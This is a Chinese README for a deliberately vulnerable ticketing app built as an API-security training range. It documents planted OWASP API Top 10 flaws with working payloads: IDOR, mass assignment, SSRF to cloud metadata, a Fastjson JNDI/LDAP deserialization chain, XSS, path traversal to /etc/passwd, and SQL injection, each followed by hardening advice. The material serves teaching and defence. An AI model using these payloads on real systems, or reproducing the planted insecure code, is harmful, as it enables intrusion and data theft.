# 巨麦票务系统 (Jumai Ticket System)

基于 Spring Boot 的票务演示系统，覆盖演唱会、体育赛事、话剧、音乐会等品类的浏览、下单、支付、优惠券、订单与物流管理，并**有意植入 OWASP API Security Top 10 (2023) 及若干常见 Web 漏洞**，供 API 安全教学与靶场演练使用。

> 本项目为教学靶场，代码、配置与数据均不具备生产安全性，禁止部署到公网或承载真实业务。

- 文档核对日期：2026-11-30（以当前源码为准）
- 服务端口：`8081`
- 数据库：本地 MySQL 5.7，库名 `jumai_ticket`，账号 `root/root`
- 漏洞仅记录于本文档，前端页面不展示漏洞说明

---

## 一、技术栈

| 组件 | 版本 / 说明 |
|---|---|
| JDK | **必须为 11**（`pom.xml` 中 `java.version=11`）。靶场仅在 JDK 11 下验证通过，请勿使用 JDK 17/21，原因见下方说明 |
| Spring Boot | 2.7.18 |
| Spring Security | 随 Boot 2.7（`permitAll` 放行，实际鉴权由 Sa-Token 完成） |
| MyBatis-Plus | 3.5.5 |
| Sa-Token | 1.37.0（`sa-token-spring-boot-starter`） |
| SpringDoc OpenAPI | 1.7.0（Swagger 3，`springdoc-openapi-ui`） |
| Fastjson | 1.2.24（autoType 默认开启，用于 API10 演示） |
| 连接池 | HikariCP（随 Boot 默认版本，`maximum-pool-size: 20`） |
| 数据库 | MySQL 5.7 |
| 构建工具 | Maven |
| 定时任务 | `@EnableScheduling` 已启用，当前未注册具体定时任务 |
| 前端 | 原生 HTML + Bootstrap 5.3.0 + Chart.js 4.4.8，静态资源内置于 `static` 目录 |

> 关于 JDK 版本：早期 README 曾记载 “Spring Boot 3.x / JDK 21”，后续又一度允许 “JDK 11/17”，均不再适用。当前工程固定为 **Spring Boot 2.7.18 + JDK 11**，且**必须使用 JDK 11 运行**：靶场的 Fastjson 1.2.24 `autoType` 演示依赖 `com.sun.rowset.JdbcRowSetImpl` 等 JDK 内部类，JDK 9+ 的模块系统在 17/21 上默认禁止反射访问这些包，会直接抛出 `InaccessibleObjectException`，挑战 23 无法复现（详见“十、已知问题与说明”第 4 条）。

---

## 二、目录结构

```
jumai/
├─ pom.xml
├─ README.md                     # 本文档（系统说明 + 漏洞清单）
├─ REPORT.md                     # 黑盒验证报告（exploit.py 输出，2026-07-04）
├─ exploit.py                    # OWASP API Top 10 黑盒验证脚本
├─ selfcheck.py                  # 全关卡自检脚本（挑战 1~23，跑完自动重置数据）
├─ jumai_code_audit_report.md    # 历史代码审计报告（部分结论已与当前代码不一致）
├─ 巨麦网-需求描述.txt             # 原始需求
├─ generate_orders.sql            # 模拟订单生成 SQL
└─ src/main/
   ├─ java/com/jumai/ticket/
   │  ├─ JumaiTicketApplication.java
   │  ├─ common/GlobalExceptionHandler.java
   │  ├─ config/{SaTokenConfig,SecurityConfig,StpInterfaceImpl,MyBatisPlusConfig}.java
   │  ├─ controller/{User,Ticket,Business,OrderLogistics,Support,System}Controller.java
   │  ├─ entity/  mapper/        # 实体与 MyBatis-Plus Mapper
   └─ resources/
      ├─ application.yml
      ├─ init.sql                # 建库建表 + 模拟数据（可重复执行）
      └─ static/                 # 前台、个人中心、管理后台页面
```

---

## 三、快速启动

0. **准备 JDK 11（强制）**：确认 `JAVA_HOME` 与 IDE 的 Project SDK、Module SDK 均指向 JDK 11，且 Language Level 不低于 11。不要在 JDK 17/21 下运行——Fastjson 1.2.24 的 autoType 利用链会被模块系统阻断，挑战 23 无法复现。
   ```
   java -version        # 应输出 11.x
   mvn -v               # 应显示 Java version: 11.x
   ```
1. **准备数据库**：启动本地 MySQL 5.7，确保账号 `root/root` 可连接。首次运行需先创建空库（应用启动即建立连接池，库不存在会直接启动失败）：
   ```sql
   CREATE DATABASE IF NOT EXISTS jumai_ticket DEFAULT CHARACTER SET utf8mb4;
   ```
   连接参数见 `src/main/resources/application.yml`，如本机账号密码不同请自行修改。
2. **启动应用**：
   ```
   mvn spring-boot:run
   ```
   或打包后运行：
   ```
   mvn clean package -DskipTests
   java -jar target/jumai-ticket-0.0.1-SNAPSHOT.jar
   ```
3. **初始化 / 重置数据**（可重复执行，一键恢复到初始状态，**只能手动触发**）：
   ```
   http://localhost:8081/api/system/init-db
   ```
   应用启动时**不再**自动执行 `init.sql`，也不会自动补齐数据，重启不会影响已有用户、订单等业务数据；首次部署后请访问一次上述地址完成建表与初始数据导入。启动阶段仅做两项只读检查：确认数据库存在、确认 `orders.pay_time` 字段存在（后者也可用 `/api/system/fix-orders-pay-time` 手动触发）。
4. **访问入口**：

| 入口 | 地址 |
|---|---|
| 前台首页 | `http://localhost:8081/index.html` |
| 秒杀专区 | `/seckill.html` |
| 登录 / 注册 / 找回密码 | `/login.html`、`/register.html`、`/forgot-password.html` |
| 验证码查看（模拟短信） | `/verify-code.html` |
| 个人中心 | `/user/dashboard.html` |
| 管理后台 | `/admin/dashboard.html` |
| Swagger UI | `http://localhost:8081/swagger-ui.html` |
| OpenAPI JSON | `http://localhost:8081/v3/api-docs` |

---

## 四、测试账号

| 账号 | 密码 | 角色 | 初始余额 | 说明 |
|---|---|---|---|---|
| `admin` | `admin123` | admin | 999999.99 | 管理后台 |
| `user1` | `123456` | user | 1000.00 | 普通用户（已填身份证与地址，可下单） |
| `user2` | `123456` | user | 500.00 | 普通用户 |

登录接口返回体中直接携带 Token，同时写入 `satoken` Cookie；前端后续请求通过 `satoken` 请求头携带。

---

## 五、功能模块

### 1. 前台

- 首页：商品分页列表、分类筛选（演唱会 / 体育赛事 / 话剧 / 音乐会）、关键词搜索、滚动加载。
- 商品详情：场次、票价、库存、描述、优惠券领取、立即购买（结算下单）、评论区（发表 / 展示 / 删除）。
- 登录：账号密码登录、手机号 + 短信验证码登录（验证码 1 分钟有效）。
- 注册、找回密码：均基于模拟短信验证码。
- 支付页：订单信息、余额、可用优惠券、优惠计算与支付。
- 验证码查看页：查询数据库中的模拟短信验证码（导航条入口）。

### 2. 个人中心

- 个人资料查看与修改（用户名、手机号、身份证、地址等）。
- 我的订单：分页列表、订单详情、待支付订单支付、取消订单、申请退款。
- 秒杀订单：在"我的订单"下方查看本人抢购成功的秒杀记录（演出名称、秒杀价、演出时间、封面与抢购时间），秒杀记录写入 `seckill_record` 表，不进入普通订单表。
- 我的优惠券、物流信息查看。
- 签到领积分（每次 +10）。

### 3. 管理后台

- 数据看板：用户 / 商品 / 订单 / 优惠券统计，订单趋势图表。
- 商品管理：新增、编辑、删除、本地图片上传。
- 订单管理：订单列表、状态变更（paid / shipped / completed / refunded）。
- 优惠券管理：列表、新增、编辑、删除（现金券 / 满减券）。
- 物流管理：物流轨迹录入与更新。
- 用户管理：列表、按用户名查询、编辑、删除。
- 系统维护：一键初始化 / 重置数据库。

### 4. 模拟能力

- 短信验证码：不真实下发，写入 `verify_code` 表，可在 `/verify-code.html` 查看。
- 第三方物流：`GET /api/support/mock-logistics?orderId=xxx` 随机返回物流状态（需登录）。
- 数据库初始化：`init.sql` 会 `DROP` 并重建全部表，插入 3 个用户、4 个商品、2 张优惠券、2 笔订单、2 条物流、2 条评论。

### 5. 鉴权模型

- Spring Security：`anyRequest().permitAll()`，关闭 CSRF，仅作为过滤链占位。
- Sa-Token：拦截 `/api/**`，校验登录态，并校验 `bootId`（应用重启后旧 Token 失效）。
- 角色来源：`StpInterfaceImpl` 从 `user.role` 字段读取（仅 `admin` / `user`）。
- 白名单（`SaTokenConfig.excludePathPatterns`）：
  `/api/user/login`、`/api/user/register`、`/api/user/reset-password`、`/api/system/init-db`、
  `/api/ticket/list`、`/api/ticket/categories`、`/api/ticket/comments/**`、
  `/api/verify-code/send`、`/api/verify-code/view`、`/v3/api-docs/**`、`/swagger-ui/**`、`/swagger-ui.html`
  （白名单中的 `/api/support/ticket-image` 在当前代码中并无对应接口，SSRF 实际入口为 `/api/ticket/image-upload`，需登录）。

---

## 六、主要接口

| 模块 | 方法与路径 | 鉴权 | 说明 |
|---|---|---|---|
| 用户 | `POST /api/user/login` | 公开 | 账号密码 / 短信验证码登录，返回 Token |
| 用户 | `POST /api/user/register` | 公开 | 注册（校验手机验证码） |
| 用户 | `POST /api/user/reset-password` | 公开 | 凭手机验证码重置密码 |
| 用户 | `GET /api/user/me` | 登录 | 当前用户信息 |
| 用户 | `GET /api/user/{userId}` | 登录 | 查询指定用户（BOLA） |
| 用户 | `GET /api/user/list` | 登录 | 用户分页列表 |
| 用户 | `POST /api/user/update` | 登录 | 更新任意用户字段 |
| 用户 | `DELETE /api/user/delete/{userId}` | 登录 | 删除用户 |
| 用户 | `PUT /api/user/profile` | 登录 | 修改个人资料 |
| 用户 | `GET /api/user/search` | 登录 | 用户名模糊查询 |
| 用户 | `POST /api/user/checkin` | 登录 | 签到领积分 |
| 商品 | `GET /api/ticket/list` | 公开 | 商品分页列表（`seckill=1` 仅返回秒杀商品） |
| 商品 | `GET /api/ticket/categories` | 公开 | 分类列表 |
| 商品 | `POST /api/ticket/seckill/{id}` | 登录 | 特价秒杀（详情页发起，同一用户同一票限购一次，无频率限制） |
| 商品 | `GET /api/ticket/seckill/my` | 登录 | 当前用户的秒杀记录（按 `user_id` 过滤，关联返回演出名称、秒杀价、演出时间与封面） |
| 商品 | `POST /api/ticket/save` | 登录 | 新增 / 修改商品 |
| 商品 | `DELETE /api/ticket/delete/{id}` | 登录 | 删除商品 |
| 商品 | `POST /api/ticket/upload` | 登录 | 本地上传图片（multipart） |
| 商品 | `POST /api/ticket/image-upload` | 登录 | 按 URL 抓取图片（SSRF） |
| 商品 | `POST /api/ticket/comment` | 登录 | 发表评论 |
| 商品 | `GET /api/ticket/comments/{ticketId}` | 公开 | 评论列表 |
| 商品 | `DELETE /api/ticket/comment/{commentId}` | 登录 | 删除评论（本人或管理员） |
| 商品 | `GET /api/ticket/file` | 登录 | 读取商品相关文件 |
| 订单 | `GET /api/order/{orderId}` | 登录 | 订单详情（BOLA） |
| 订单 | `POST /api/order/refund/{orderId}` | 登录 | 申请退款 |
| 订单 | `POST /api/order/cancel/{orderId}` | 登录 | 取消未支付订单并回补库存 |
| 订单 | `GET /api/v1/order/list` | 登录 | 旧版订单列表（不做用户过滤） |
| 订单 | `GET /api/v2/order/list` | 登录 | 新版订单列表（按当前用户过滤） |
| 订单 | `POST /api/admin/order/update-status` | 登录 | 修改订单状态（无角色校验） |
| 支付 | `POST /api/checkout` | 登录 | 结算下单（需已填身份证与地址） |
| 支付 | `POST /api/pay` | 登录 | 余额支付（可叠加优惠券） |
| 物流 | `GET /api/logistics/{logisticsId}` | 登录 | 物流详情（按物流记录内部主键查询，BOLA） |
| 物流 | `POST /api/admin/logistics/save` | 登录 | 新增 / 修改物流 |
| 物流 | `POST /api/logistics/update` | 登录 | 接收第三方物流回调（Fastjson） |
| 优惠券 | `POST /api/coupon/receive` | 登录 | 领取优惠券（`couponId` 表单参数） |
| 优惠券 | `GET /api/coupon/check/{couponId}` | 登录 | 是否已领取 |
| 优惠券 | `GET /api/user/coupon/my` | 登录 | 我的优惠券 |
| 优惠券 | `GET /api/admin/coupon/list` | 登录 | 优惠券列表 |
| 优惠券 | `POST /api/admin/coupon/save` | 登录 | 新增 / 修改优惠券 |
| 优惠券 | `DELETE /api/admin/coupon/delete/{id}` | 登录 | 删除优惠券 |
| 辅助 | `POST /api/verify-code/send` | 公开 | 发送模拟验证码（`phone` 表单参数） |
| 辅助 | `GET /api/verify-code/view` | 公开 | 查看全部验证码 |
| 辅助 | `POST /api/verify-code/check` | 登录 | 校验手机验证码（`phone`、`code` 表单参数，1 分钟有效） |
| 辅助 | `GET /api/support/mock-logistics` | 登录 | 第三方物流 Mock |
| 系统 | `GET /api/system/init-db` | 公开 | 初始化 / 重置数据库 |
| 系统 | `GET /api/system/fix-orders-pay-time` | 登录 | 补齐 `orders.pay_time` 字段 |

除特别说明外，登录态通过请求头 `satoken: <Token>` 或同名 Cookie 传递；`@RequestBody` 接口使用 JSON，`@RequestParam` 接口使用查询串或 `application/x-www-form-urlencoded`。

---

## 七、漏洞清单（OWASP API Security Top 10 2023）

> 状态说明：“已植入”指代码层面可复现；“受配置限制”指功能存在但需满足前置条件（如登录、目录存在、数据状态）；“已验证”引用 `REPORT.md`（2026-07-04，端口 8081）的实测结论。

### 1. API1:2023 —— 失效的对象级授权（BOLA）

- **漏洞点**：`GET /api/user/{userId}`、`GET /api/order/{orderId}`、`GET /api/logistics/{logisticsId}`
- **描述**：接口直接按路径中的 ID 返回对象，未校验该对象是否属于当前登录用户；返回的用户对象还包含明文密码、身份证、余额等敏感字段。
- **状态**：已植入（已验证：`user1` 可读取 `admin`、`user2` 资料，及他人订单、物流）。
- **Payload**（先登录 `user1` 获取 Token）：

```http
GET /api/user/3 HTTP/1.1
Host: localhost:8081
satoken: <user1 的 Token>
```

```http
GET /api/order/2 HTTP/1.1
satoken: <user1 的 Token>
```

```http
GET /api/logistics/2 HTTP/1.1
satoken: <user1 的 Token>
```

- **加固建议**：校验 `StpUtil.getLoginIdAsLong()` 与对象归属一致，非管理员拒绝；输出层裁剪敏感字段（密码、身份证、余额等）。

### 2. API2:2023 —— 失效的身份认证

- **漏洞点**：`POST /api/user/login`、`POST /api/user/register`、`GET /api/verify-code/view`
- **描述**：登录无失败次数限制、无锁定、无频率控制；验证码仅 4 位数字且查询接口匿名开放；密码明文存储与比对；登录成功后在响应体中明文返回 Token；注册接口不校验密码强度。
- **状态**：已植入（已验证：连续错误密码不触发锁定；匿名可查看全量验证码）。
- **Payload**：

```http
POST /api/user/login HTTP/1.1
Content-Type: application/json

{"username":"user1","password":"123456","type":"password"}
```

连续提交错误密码即可验证无锁定；结合 `/api/verify-code/view` 可直接读取短信验证码：

```http
GET /api/verify-code/view HTTP/1.1
```

- **加固建议**：失败计数与锁定、图形/行为验证码、密码哈希（BCrypt/Argon2）、Token 经 HttpOnly Cookie 下发、验证码查询接口移出公网。

### 3. API3:2023 —— 失效的对象属性级授权（Mass Assignment）

- **漏洞点**：`PUT /api/user/profile`、`POST /api/user/update`
- **描述**：接口以实体对象直接接收请求体并 `updateById`，未做字段白名单，普通用户可改写 `role`、`balance`、`points` 等敏感字段；`/api/user/update` 亦未限制操作对象。
- **状态**：已植入（已验证：`balance` 与 `role` 均可被普通用户改写）。
- **Payload**：

```http
PUT /api/user/profile HTTP/1.1
Content-Type: application/json
satoken: <user1 的 Token>

{"username":"user1","balance":999999,"role":"admin"}
```

```http
POST /api/user/update HTTP/1.1
Content-Type: application/json
satoken: <user1 的 Token>

{"id":3,"balance":88888,"role":"admin"}
```

- **加固建议**：使用专用 DTO 仅接收允许字段，敏感字段服务端强制覆盖；更新接口增加角色与对象归属校验。

### 4. API4:2023 —— 不受限制的资源消耗

- **漏洞点**：`GET /api/ticket/list`、`POST /api/ticket/seckill/{id}`
- **描述**：分页参数 `size` 无服务端上限；秒杀接口无令牌桶/限流/验证码，可被脚本高频调用造成 CPU 与连接耗尽。前台"秒杀专区"页面（`/seckill.html`）只展示秒杀商品与时段，点击"查看详情"进入商品详情页后才发起秒杀；后端限制同一用户对同一秒杀票只能成功抢购一次（`seckill_record` 唯一键兜底），但未限制请求频率，也未对库存扣减做原子控制。秒杀商品在数据库初始化时生成，开始时间为初始化时刻，24 小时内结束；其中永彬Ryan.B 特惠票库存为 1，用于课堂演示超卖。
- **状态**：已植入（已验证：`size=1000000` 正常返回；连续请求未触发 429）。
- **Payload**：

```http
GET /api/ticket/list?page=1&size=1000000 HTTP/1.1
```

```http
POST /api/ticket/seckill/1 HTTP/1.1
satoken: <任意登录用户 Token>
```

- **加固建议**：`size` 上限（如 100）、分页总数上限、网关限流与接口级并发控制。

### 5. API5:2023 —— 失效的功能级授权

- **漏洞点**：`POST /api/ticket/save`、`DELETE /api/ticket/delete/{id}`、`POST /api/user/update`、`DELETE /api/user/delete/{userId}`、`POST /api/admin/order/update-status`、`/api/admin/coupon/*`、`POST /api/admin/logistics/save`
- **描述**：仅校验登录，未调用 `StpUtil.checkRole("admin")`，普通用户可执行管理员功能（增删商品、改价、改订单状态、管理优惠券与物流、改删用户）。
- **状态**：已植入（已验证：普通用户新增 / 删除商品、调用用户更新接口成功；订单状态接口因“已完成订单不可退款”业务规则返回拦截，但接口本身仍未做角色校验）。
- **Payload**：

```http
POST /api/ticket/save HTTP/1.1
Content-Type: application/json
satoken: <user1 的 Token>

{"name":"HACKED_TICKET","category":"测试","price":0.01,"stock":9999,"imageUrl":"/uploads/1776429269285_default.jpg","description":"BFLA_insert"}
```

```http
DELETE /api/ticket/delete/1 HTTP/1.1
satoken: <user1 的 Token>
```

```http
POST /api/admin/order/update-status?orderId=1&status=shipped HTTP/1.1
satoken: <user1 的 Token>
```

- **加固建议**：管理接口统一角色校验或路由级权限拦截；前后端同时校验，不依赖前端隐藏菜单。

### 6. API6:2023 —— 对敏感业务流的无限制访问（条件竞争 / 业务逻辑）

- **漏洞点**：`POST /api/coupon/receive`、`POST /api/checkout`、`POST /api/user/checkin`
- **描述**：
  - 领券：先查后插且中间 `Thread.sleep(100)`，无锁、无唯一约束，并发可重复领取；
  - 结算：读库存→`Thread.sleep(200)`→写库存，非原子操作，高并发可超卖；
  - 签到：无日期校验，可无限刷积分。
- **状态**：已植入（已验证：10 并发领券全部成功；签到连续调用积分持续增长；结算并发验证因测试脚本先删除商品导致空指针而失败，需重置数据后重测）。
- **Payload**：

```http
POST /api/coupon/receive?couponId=1 HTTP/1.1
Content-Type: application/x-www-form-urlencoded
satoken: <user1 的 Token>
```

并发发送 10～50 个上述请求即可观察重复领取；结算接口：

```http
POST /api/checkout?ticketId=1 HTTP/1.1
satoken: <user1 的 Token>
```

```http
POST /api/user/checkin HTTP/1.1
satoken: <user1 的 Token>
```

- **加固建议**：领券加分布式锁 / 唯一索引 `(user_id, coupon_id)`；库存使用 `UPDATE ticket SET stock = stock - 1 WHERE id = ? AND stock > 0` 或乐观锁；签到记录日期并做幂等。

### 7. API7:2023 —— 服务端请求伪造（SSRF）

- **漏洞点**：`POST /api/ticket/image-upload`
- **描述**：服务端直接对用户提供的 `imageUrl` 发起请求并读取全部字节，未限制协议、内网地址或重定向，可用于探测内网服务与云元数据地址。
- **状态**：已植入（已验证：对内网 127.0.0.1:8081、127.0.0.1:3306、169.254.169.254 的请求均由服务端发起，响应回显目标状态或错误信息）。
- **Payload**（需登录，`imageUrl` 为查询参数）：

```http
POST /api/ticket/image-upload?imageUrl=http://169.254.169.254/latest/meta-data/ HTTP/1.1
satoken: <user1 的 Token>
```

```http
POST /api/ticket/image-upload?imageUrl=http://127.0.0.1:3306/ HTTP/1.1
satoken: <user1 的 Token>
```

- **加固建议**：协议白名单（仅 http/https）、解析后 IP 黑名单（内网 / 回环 / 链路本地）、禁止重定向、统一出口代理并限制响应大小。

### 8. API8:2023 —— 安全配置错误

- **漏洞点**：`/swagger-ui.html`、`/v3/api-docs`、`GET /api/system/init-db`、全局异常处理
- **描述**：生产形态下 Swagger 文档匿名开放，可直接在线调试；数据库初始化 / 重置接口无鉴权，任意匿名用户可清空并重建数据；不存在的路由返回 500（而非 404）并在响应中暴露 `timestamp`、`path` 等内部信息，业务异常还会返回 `系统异常: <原始异常信息>`；Spring Security 关闭 CSRF 且全量放行。
- **状态**：已植入（已验证：匿名可访问 Swagger 与 `init-db`；`GET /api/does-not-exist-xyz` 返回 500 并带错误结构）。
- **Payload**：

```http
GET /v3/api-docs HTTP/1.1
```

```http
GET /api/system/init-db HTTP/1.1
```

- **加固建议**：按环境关闭 Swagger；运维接口鉴权或仅内网可达；异常统一话术与错误码，服务端记录详细日志；恢复 CSRF 与最小放行策略。

### 9. API9:2023 —— 资产管理不当

- **漏洞点**：`GET /api/v1/order/list`（旧版）与 `GET /api/v2/order/list`（新版）；`GET /api/system/fix-orders-pay-time`
- **描述**：新旧两版订单接口并存。新版按 `user_id` 过滤；旧版仅校验登录、不做用户过滤，任意登录用户可拉取全平台订单。运维接口 `fix-orders-pay-time` 亦保留在业务路由中。
- **状态**：受配置限制（Sa-Token 白名单未放开 `/api/v1/order/list`，匿名访问返回 401；代码层面旧版无 `user_id` 过滤，任意登录用户均可读取全量订单，`REPORT.md` 因使用匿名请求而记为 FAIL）。若需演示“完全未授权访问旧接口”，可将该路径加入 `SaTokenConfig` 白名单。
- **Payload**：

```http
GET /api/v1/order/list?page=1&size=10 HTTP/1.1
satoken: <user1 的 Token>
```

对照新版：

```http
GET /api/v2/order/list?page=1&size=10 HTTP/1.1
satoken: <user1 的 Token>
```

- **加固建议**：下线旧版本接口与调试接口；版本化路由统一接入鉴权；建立 API 资产清单与变更审计。

### 10. API10:2023 —— 不安全的 API 消费（反序列化）

- **漏洞点**：`POST /api/logistics/update`
- **描述**：模拟接收第三方物流回调时，将请求体字符串直接交给 Fastjson `JSON.parse` 解析，未限制类型、未做白名单或签名校验。攻击者控制“第三方系统”即可投递恶意序列化载荷。
- **状态**：已植入（可完整利用，**需 JDK 11**）。`pom.xml` 中 Fastjson 版本为 `1.2.24`，该版本默认开启 autoType 且无白名单校验，`@type` 会被直接实例化：
  1. 探测级：`java.net.InetAddress` 载荷触发 DNS 请求，可在 DNSLog 平台看到回连记录；
  2. 完整链：`com.sun.rowset.JdbcRowSetImpl` + `dataSourceName` 触发 JNDI lookup，配合 LDAP/RMI 恶意服务实现 RCE。该链路依赖 `com.sun.rowset` 的可反射访问，在 JDK 17/21 上会被模块系统拦截（`InaccessibleObjectException`），因此靶场固定使用 JDK 11。
- **Payload**：

探测级（DNSLog）：

```http
POST /api/logistics/update HTTP/1.1
Content-Type: application/json
satoken: <user1 的 Token>

"{\"@type\":\"java.net.InetAddress\",\"val\":\"your-id.dnslog.cn\"}"
```

完整链（JNDI）：

```http
POST /api/logistics/update HTTP/1.1
Content-Type: application/json
satoken: <user1 的 Token>

{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://127.0.0.1:1389/exploit","autoCommit":true}
```

返回 `更新成功` 或 JNDI 连接异常，均说明 `@type` 已被服务端实际实例化；若返回 `autoType is not support`，说明当前运行的 Fastjson 版本不是 1.2.24，请检查依赖是否被覆盖。

正常对照：

```json
"{\"orderId\":\"1\",\"status\":\"updated\",\"time\":\"2026-01-01 10:00:00\"}"
```

- **加固建议**：使用 `JSON.parseObject(text, LogisticsCallback.class)` 等固定类型解析，禁用 autoType；对回调做签名、时间戳与来源 IP 校验；升级至安全版本。

---

## 八、附加漏洞

### 11. 存储型 XSS（评论）

- **漏洞点**：`POST /api/ticket/comment` + 详情页渲染
- **描述**：评论内容原样入库，前端使用模板字符串拼接到 `innerHTML`，未做 HTML 转义。
- **状态**：已植入（已验证：脚本入库并在评论列表原样回显）。
- **Payload**：

```http
POST /api/ticket/comment HTTP/1.1
Content-Type: application/json
satoken: <user1 的 Token>

{"ticketId":1,"content":"<img src=x onerror=alert(document.domain)>"}
```

浏览 `/detail.html?id=1` 即触发。评论列表接口 `GET /api/ticket/comments/1` 匿名可读，便于验证入库内容。

- **加固建议**：输出编码 / 富文本白名单过滤；启用 CSP；前端避免 `innerHTML` 直出用户输入。

### 12. 路径遍历 / 任意文件读取（条件可用）

- **漏洞点**：`GET /api/ticket/file`
- **描述**：以 `"src/main/resources/static/images/" + filename` 拼接路径后直接 `Files.readAllBytes`，未过滤 `..`、未做规范化校验。
- **状态**：受配置限制。接口需登录；且仓库中不存在 `src/main/resources/static/images` 目录，路径解析会因中间目录缺失而失败，当前实际返回 `读取失败: ...`。在运行目录手工创建该目录后即可复现（旧文档中的 `../../../../application.yml` 层级不正确）。
- **Payload**（登录后，且 `src/main/resources/static/images` 存在）：

```http
GET /api/ticket/file?filename=../../../resources/application.yml HTTP/1.1
satoken: <user1 的 Token>
```

```http
GET /api/ticket/file?filename=../../../../../../etc/passwd HTTP/1.1
satoken: <user1 的 Token>
```

- **加固建议**：规范化后校验 `startsWith` 基准目录；过滤 `..` 与绝对路径；文件服务与业务接口分离并做权限控制。

### 13. 日志泄露敏感数据

- **漏洞点**：`UserController.login` 的 `log.info("用户登录请求: {}", loginReq)`
- **描述**：完整登录请求体（含用户名、明文密码、验证码）写入应用日志；当前未提供独立的日志查询接口，需通过控制台或日志文件查看。
- **状态**：已植入（代码层面）。
- **验证**：登录任意账号后查看应用控制台输出，可见 `用户登录请求: {username=..., password=...}`。

### 14. 越权退款（业务逻辑）

- **漏洞点**：`POST /api/order/refund/{orderId}`
- **描述**：仅校验订单状态（`completed` 拒绝），未校验订单归属，任意登录用户可将他人订单置为 `refunded`。
- **状态**：已植入。
- **Payload**：

```http
POST /api/order/refund/2 HTTP/1.1
satoken: <user1 的 Token>
```

### 15. 无限制签到刷积分

- **漏洞点**：`POST /api/user/checkin`
- **描述**：无日期 / 次数校验，可无限调用，每次 +10 积分。
- **状态**：已植入（已验证：连续 3 次签到积分由 100 增至 130）。

### 16. MyBatis SQL 注入

- **漏洞点**：`GET /api/user/search?username=...`
- **状态**：**已植入并验证可利用**。`UserMapper.findByUsernameVulnerable` 使用 `${username}` 直接字符串拼接：

  ```java
  @Select("SELECT * FROM user WHERE username LIKE '%${username}%'")
  List<User> findByUsernameVulnerable(@Param("username") String username);
  ```

  `${}` 不经 JDBC 预编译，用户输入原样进入 SQL 语句；`#{}` 写法（`LIKE CONCAT('%', #{username}, '%')`）才是安全版本。
- **验证**：需登录后携带 `satoken` 请求头。

  ```http
  GET /api/user/search?username=%27%20OR%201%3D1%20%23 HTTP/1.1
  satoken: <admin 的 Token>
  ```

  参数解码为 `' OR 1=1 #`，MyBatis 实际下发 SQL：

  ```sql
  SELECT * FROM user WHERE username LIKE '%' OR 1=1 #%'
  ```

  结果由正常查询的 2 条（`user1`、`user2`）变为 103 条全量用户，注入成立。注意 `#` 需 URL 编码为 `%23`；`--` 注释符因 Controller 会 `trim()` 掉尾部空格而不可靠。
- **其他已验证 Payload**：
  - `%' UNION SELECT 999,'sqli_probe','x','user',0,'1','1','addr',0 #`（UNION 注入，user 表 9 列，返回 104 条，含伪造行 `sqli_probe`）
  - `%' AND SLEEP(0.05) #`（时间盲注；SLEEP 会按返回行数逐行执行，103 行累计约 5 秒，取值需按行数折算）
- **加固建议**：坚持 `#{}` 预编译；对输入做长度与字符白名单校验。

---

## 九、黑盒验证

`exploit.py` 对 `http://localhost:8081` 发起纯 HTTP 黑盒请求，逐项核对预期行为，输出 `REPORT.md`。

```
pip install requests
python exploit.py
```

> 注意：脚本会创建 / 删除商品、修改用户余额与订单状态，结尾会调用 `init-db` 重置数据。请勿在包含真实数据的库上执行。

`REPORT.md`（2026-07-04）结果摘要：

| # | 风险 | 结果 | 未通过项原因 |
|---|---|---|---|
| 1 | BOLA | PASS 4/5 | 未登录访问 `/api/v1/order/list` 被 Sa-Token 拦截（401） |
| 2 | Broken Auth | PASS 3/3 | — |
| 3 | Mass Assignment | PASS 2/2 | — |
| 4 | Resource Consumption | PASS 2/2 | — |
| 5 | BFLA | PASS 4/5 | 修改订单状态被“已完成订单不可退款”规则拦截（接口仍缺角色校验） |
| 6 | Business Flow | PASS 2/3 | 结算并发验证时商品已被前序用例删除，触发空指针 |
| 7 | SSRF | PASS 3/3 | — |
| 8 | Misconfiguration | PASS 3/4 | 安全响应头实际已由 Spring Security 下发（该用例判定逻辑与预期相反） |
| 9 | Inventory | FAIL 0/2 | v1 / v2 均因登录拦截返回 401，未完成“旧接口未授权”对照 |
| 10 | Unsafe Consumption | PASS 2/2 | — |
| 附加 | XSS | PASS | — |
| 附加 | 任意文件读取 | FAIL | 接口需登录且 `static/images` 目录不存在 |

结论：十类风险在代码层面均已植入；报告中的 FAIL 项主要由鉴权白名单配置、测试顺序（API5 用例先删除了 `ticketId=1` 的商品，导致 API6 结算用例读到空对象）与用例判定口径造成，而非功能缺失。将 `/api/v1/order/list`、`/api/system/fix-orders-pay-time` 加入白名单，重置数据，并把结算用例改为未被删除的商品（如 `ticketId=2`）后即可复现全部场景。

### selfcheck.py —— 全关卡自检

`selfcheck.py` 是本仓库自带的一键自检脚本，覆盖**挑战 1 ~ 23**，用于部署后确认靶场是否处于可教学状态。

```
pip install requests
python selfcheck.py
```

执行流程：

1. **连通性预检**：请求 `/api/ticket/categories`，服务未启动则直接退出并提示；
2. **预登录**：先拿 `user1` / `user2` 的 `satoken`（挑战 6 会修改 `user1` 密码，因此必须在跑挑战前取完 token）；另用短信验证码注册临时账号 `selfcheck01`（手机号 `13800009999`），供并发领券、秒杀用例使用，避免污染正式账号数据；
3. **逐关验证**：挑战 1 ~ 17、19 ~ 23 顺序执行，每关打印判定结果、关键响应片段与耗时；
4. **末尾重置**：挑战 18（匿名调用 `/api/system/init-db`）放在最后执行，本身即"匿名重置数据库"漏洞验证，同时兼作数据还原；随后轮询 `/api/ticket/list` 的 `total`，等待后台补齐 5 万条票（上限 180 秒）；
5. **汇总输出**：打印各关通过/失败表格与总耗时，存在未通过关卡时返回退出码 1，便于 CI 或脚本调用判断。

判定口径说明：

| 关卡类型 | 判定方式 |
|---|---|
| 越权读取（1~3、9、20） | 用低权限 token 读到他人/全量数据即判通过 |
| 认证类（4~6） | 从 `/api/verify-code/view` 取验证码并成功登录/重置密码即判通过 |
| 批量赋值（7~8） | 提交 `balance` / `role` 等敏感字段且落库生效即判通过 |
| 并发类（13~14） | 10 线程并发请求，出现重复领券或超卖即判通过 |
| 反序列化（23） | 提交含 `@type` 的 JSON 未被拦截（返回"更新成功"）即判通过 |

前置条件与注意：

1. 应用已在 `http://localhost:8081` 运行，数据库为可重置状态；
2. 脚本会写入测试数据（新增票、改余额、发券、秒杀记录等），**结束时会调用 `init-db` 重置**，请勿在含真实数据的库上执行；
3. 挑战 23 需 **JDK 11** 环境下运行服务端，否则 `@type` 载荷会因模块限制失败（详见第十章第 4 条）；
4. 脚本 `trust_env = False`，不走系统代理，避免代理干扰本机请求。

---

## 十、已知问题与说明

